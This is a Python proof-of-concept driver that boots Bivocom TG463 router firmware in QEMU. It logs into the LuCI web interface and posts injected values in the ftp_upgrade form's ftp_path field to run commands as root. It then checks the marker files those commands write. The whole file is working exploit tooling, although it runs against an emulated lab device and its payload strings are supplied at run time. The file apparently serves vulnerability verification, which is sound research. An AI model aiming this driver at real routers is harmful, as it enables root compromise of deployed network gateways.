#!/usr/bin/env python3
"""B06-16 (Bivocom TG463) live PoC driver.

Boots the vendor rootfs (packed as initramfs by pack.py) on qemu-system-mipsel / Malta with a
Debian 4.19 MIPS Malta kernel, waits for the vendor init to finish, then drives LuCI over the
host-forwarded port:
  0. GET /                         (sanity)
  1. POST ftp_upgrade + payload WITHOUT a session   -> must be the login page (negative control)
  2. GET marker                    -> must be 404 (nothing executed unauthenticated)
  3. POST /cgi-bin/luci username/admin + password   -> session cookie + ;stok= token
  4. GET  ftp_upgrade with the session              -> the FTP Upgrade form
  5. POST ftp_upgrade with ftp_path=<payload1>      -> command injection (root)
  6. GET marker                    -> output of the injected command
  7. POST ftp_upgrade with ftp_path=<payload2>      -> vendor image gate on a forged image
  8. GET gate marker
usage: run_poc.py <out_dir> <vendor.cpio.gz> <vmlinux> <lab_password> <payload1> <payload2>
"""
import datetime, hashlib, http.client, json, re, shlex, socket, subprocess, sys, time, traceback, urllib.parse
from pathlib import Path

out, cpio, kernel = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3])
password, payload1, payload2 = sys.argv[4], sys.argv[5], sys.argv[6]
console, observer, httplog, vmlog = out / 'console.log', out / 'observer.log', out / 'poc_http.txt', out / 'vm.log'
pidfile = out / 'qemu.pid'
FTP = '/cgi-bin/luci/admin/administrate/ftp_upgrade'
t0 = time.monotonic()


def log(*v):
    line = '%s +%.1fs %s' % (datetime.datetime.now().astimezone().isoformat(timespec='seconds'),
                             time.monotonic() - t0, ' '.join(str(x) for x in v))
    print(line, flush=True)
    with vmlog.open('a') as f:
        f.write(line + '\n')


def rd(p):
    return p.read_bytes() if p.is_file() else b''


def sha(p):
    return hashlib.sha256(p.read_bytes()).hexdigest()


s = socket.socket()
s.bind(('127.0.0.1', 0))
port = s.getsockname()[1]
s.close()
args = ['qemu-system-mipsel', '-name', 'B06-16-poc', '-no-user-config', '-M', 'malta', '-cpu', '24Kf', '-m', '256',
        '-accel', 'tcg', '-kernel', str(kernel), '-initrd', str(cpio),
        '-append', 'console=ttyS0,115200 rdinit=/lab/start rootfstype=ramfs panic=0 loglevel=7',
        '-display', 'none', '-monitor', 'none', '-serial', 'file:' + str(console),
        '-serial', 'file:' + str(observer), '-no-reboot',
        '-nic', 'user,model=pcnet,restrict=on,net=192.168.1.0/24,host=192.168.1.2,'
                'hostfwd=tcp:127.0.0.1:%d-192.168.1.1:80' % port,
        '-pidfile', str(pidfile)]
httplog.write_bytes(b'')
res = {'qemu_command': shlex.join(args), 'host_port': port,
       'kernel_sha256': sha(kernel), 'initramfs_sha256': sha(cpio),
       'payload1': payload1, 'payload2': payload2}


def req(label, method, path, body=None, cookie=None, timeout=150):
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=timeout)
    hdrs = {'Host': '192.168.1.1', 'Connection': 'close'}
    if body is not None:
        hdrs['Content-Type'] = 'application/x-www-form-urlencoded'
    if cookie:
        hdrs['Cookie'] = cookie
    lines = ['\n##### [%s] %s %s' % (label, method, path)]
    for k, v in hdrs.items():
        lines.append('> %s: %s' % (k, v))
    if body is not None:
        lines.append('> [body] ' + body.decode('utf-8', 'replace'))
    try:
        c.request(method, path, body=body, headers=hdrs)
        r = c.getresponse()
        status, reason, rh, data = r.status, r.reason, r.getheaders(), r.read()
    except Exception as e:  # noqa
        lines.append('!! request failed: %r' % (e,))
        status, reason, rh, data = None, repr(e), [], b''
    finally:
        c.close()
    lines.append('< HTTP/1.1 %s %s' % (status, reason))
    for k, v in rh:
        lines.append('< %s: %s' % (k, v))
    text = data.decode('utf-8', 'replace')
    shown = text if len(text) < 7000 else text[:7000] + '\n...[truncated, %d body bytes]...' % len(data)
    lines.append('< [body]\n' + shown)
    with httplog.open('a') as f:
        f.write('\n'.join(lines) + '\n')
    log(label, method, re.sub(r';stok=[a-fA-F0-9]+', ';stok=<token>', path)[:100], '->', status, reason, 'body_bytes', len(data))
    return status, rh, data


def form(**kw):
    return urllib.parse.urlencode(kw).encode()


log(subprocess.run(['qemu-system-mipsel', '--version'], capture_output=True, text=True).stdout.splitlines()[0])
log(shlex.join(args))
with (out / 'qemu.stderr').open('wb') as errf:
    vm = subprocess.Popen(args, stdin=subprocess.DEVNULL, stdout=errf, stderr=errf)
log('started pid', vm.pid)
res['qemu_pid'] = vm.pid
try:
    for i in range(330):
        if vm.poll() is not None:
            log('QEMU exited early rc=', vm.returncode)
            break
        if b'System boot complete' in rd(console):
            log('vendor console reports boot completion')
            time.sleep(8)
            break
        if b'Kernel panic' in rd(console):
            log('kernel panic seen on console')
            time.sleep(3)
            break
        if i % 30 == 29:
            log('waiting for init, console bytes', len(rd(console)))
        time.sleep(1)
    ready = False
    for i in range(45):
        if vm.poll() is not None:
            break
        try:
            c = http.client.HTTPConnection('127.0.0.1', port, timeout=10)
            c.request('GET', '/', headers={'Host': '192.168.1.1', 'Connection': 'close'})
            r = c.getresponse()
            r.read()
            ready = r.status == 200
            c.close()
        except Exception:  # noqa
            ready = False
        if ready:
            log('HTTP 80 reachable through hostfwd 127.0.0.1:%d -> 192.168.1.1:80' % port)
            break
        time.sleep(2)
    res['http_ready'] = ready
    if ready:
      try:
        req('0-boot', 'GET', '/')
        fields = dict(save_config='2', ftp_flash='2', ftp_ip='127.0.0.1', ftp_port='2121',
                      ftp_username='u', ftp_password='p')
        st, h, b = req('1-unauth-post', 'POST', FTP, form(ftp_path=payload1, **fields))
        res['unauth_post_status'] = st
        res['unauth_post_is_login_page'] = b'Authorization Required' in b
        st, h, b = req('2-unauth-marker', 'GET', '/b0616_poc.txt')
        res['unauth_marker_status'] = st
        st, h, b = req('3-login', 'POST', '/cgi-bin/luci', form(username='admin', password=password))
        cookie = tok = None
        for k, v in h:
            if k.lower() == 'set-cookie':
                m = re.search(r'sysauth=([a-fA-F0-9]+)', v)
                if m:
                    cookie = 'sysauth=' + m.group(1)
        m = re.search(rb';stok=([a-fA-F0-9]+)', ' '.join(v for k, v in h).encode() + b)
        tok = m.group(1).decode() if m else None
        res['login_status'] = st
        res['login_cookie_received'] = bool(cookie)
        res['login_stok_received'] = bool(tok)
        res['login_invalid_credentials'] = b'Invalid username' in b
        if cookie and tok:
            auth = '/cgi-bin/luci/;stok=%s/admin/administrate/ftp_upgrade' % tok
            st, h, b = req('4-auth-page', 'GET', auth, cookie=cookie)
            res['auth_page_status'] = st
            res['auth_page_is_ftp_form'] = (b'ftp_flash' in b and b'Authorization Required' not in b)
            st, h, b = req('5-inject-p1', 'POST', auth, form(ftp_path=payload1, **fields), cookie=cookie)
            res['inject1_status'] = st
            res['inject1_page_shows_invalid_image'] = b'does not contain a supported format' in b
            st, h, b = req('6-marker', 'GET', '/b0616_poc.txt')
            res['marker_status'] = st
            res['marker_body'] = b.decode('utf-8', 'replace')
            st, h, b = req('7-inject-p2', 'POST', auth, form(ftp_path=payload2, **fields), cookie=cookie)
            res['inject2_status'] = st
            st, h, b = req('8-gate', 'GET', '/b0616_gate.txt')
            res['gate_status'] = st
            res['gate_body'] = b.decode('utf-8', 'replace')
            req('9-after', 'GET', '/')
        elif cookie:
            st, h, b = req('5-inject-p1-nostok', 'POST', FTP, form(username='admin', password=password, ftp_path=payload1, **fields))
            res['inject1_status'] = st
            st, h, b = req('6-marker', 'GET', '/b0616_poc.txt')
            res['marker_status'] = st
            res['marker_body'] = b.decode('utf-8', 'replace')
      except Exception:  # noqa
        log('driver error:\n' + traceback.format_exc())
    # give the guest observer time for one more sample that lists the marker files
    have = rd(observer).count(b'=== END SNAPSHOT ===')
    for i in range(30):
        if vm.poll() is not None or rd(observer).count(b'=== END SNAPSHOT ===') > have:
            time.sleep(2)
            break
        time.sleep(1)
finally:
    if vm.poll() is None:
        log('SIGTERM pid', vm.pid)
        vm.terminate()
        try:
            vm.wait(timeout=20)
        except subprocess.TimeoutExpired:
            vm.kill()
            vm.wait()
    log('reaped pid', vm.pid, 'rc=', vm.returncode)
    if pidfile.exists():
        pidfile.unlink()
    left = subprocess.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
    mine = [l for l in left.splitlines() if 'B06-16-poc' in l or str(out) in l]
    log('qemu-system processes left for this run:', len(mine))
    res['qemu_returncode'] = vm.returncode
    res['qemu_left_for_this_run'] = len(mine)
    (out / 'result.json').write_text(json.dumps(res, indent=1) + '\n')
    for k in ('unauth_post_status', 'unauth_post_is_login_page', 'unauth_marker_status', 'login_status',
              'login_cookie_received', 'login_stok_received', 'login_invalid_credentials', 'auth_page_status',
              'auth_page_is_ftp_form', 'inject1_status', 'inject1_page_shows_invalid_image', 'marker_status',
              'inject2_status', 'gate_status'):
        log(k, '=', res.get(k))
